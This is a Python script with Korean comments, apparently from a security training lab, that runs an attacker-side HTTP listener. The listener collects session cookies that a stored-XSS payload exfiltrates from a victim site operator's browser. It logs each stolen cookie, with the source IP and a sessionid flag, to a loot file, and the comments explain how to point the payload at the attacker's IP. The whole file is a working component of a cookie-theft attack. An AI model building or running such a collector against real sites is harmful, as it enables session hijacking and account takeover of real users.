#!/usr/bin/env python3
# [실습] 공격자 수집기 — 피해 사이트가 아니라 '공격자가 따로 띄우는' 로컬 리스너.
#
# 저장형 XSS(시나리오 B)로 운영자 브라우저가 document.cookie 를 이 서버로 보낸다.
# 피해 포트폴리오 사이트에는 수집 엔드포인트가 전혀 없다(실제 서비스처럼 보이게).
#
# 사용(공격자 측에서 공격 전에 1회):
#     python scripts/attacker_collector.py [port]
#   - 기본 포트 9000. 받은 쿠키를 콘솔과 attacker_loot.log 에 기록한다.
#   - 피해자/공격자가 같은 머신이면 payload 주소는 http://127.0.0.1:9000,
#     다른 호스트면 공격자 IP 로 바꾼다.
import sys
from datetime import datetime
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urlparse, parse_qs

LOG = "attacker_loot.log"


class Handler(BaseHTTPRequestHandler):
    def _capture(self):
        q = parse_qs(urlparse(self.path).query)
        cookie = (q.get("c") or [""])[0]
        has_sid = "sessionid=" in cookie
        line = "%s\t%s\tsessionid=%s\t%s" % (
            datetime.now().isoformat(),
            self.client_address[0],
            "Y" if has_sid else "N",
            cookie,
        )
        print("[수신] " + line)
        try:
            with open(LOG, "a", encoding="utf-8") as fp:
                fp.write(line + "\n")
        except OSError:
            pass
        self.send_response(200)
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        self.end_headers()
        self.wfile.write(b"ok")

    def do_GET(self):
        self._capture()

    def do_POST(self):
        self._capture()

    def log_message(self, *args):
        pass  # 기본 접근 로그 억제(수신 라인만 출력)


def main():
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 9000
    print("공격자 수집기 가동: http://0.0.0.0:%d/  (쿠키는 ?c= 로 수신 → %s 기록)" % (port, LOG))
    print("중지: Ctrl+C")
    try:
        HTTPServer(("0.0.0.0", port), Handler).serve_forever()
    except KeyboardInterrupt:
        print("\n중지됨")


if __name__ == "__main__":
    main()
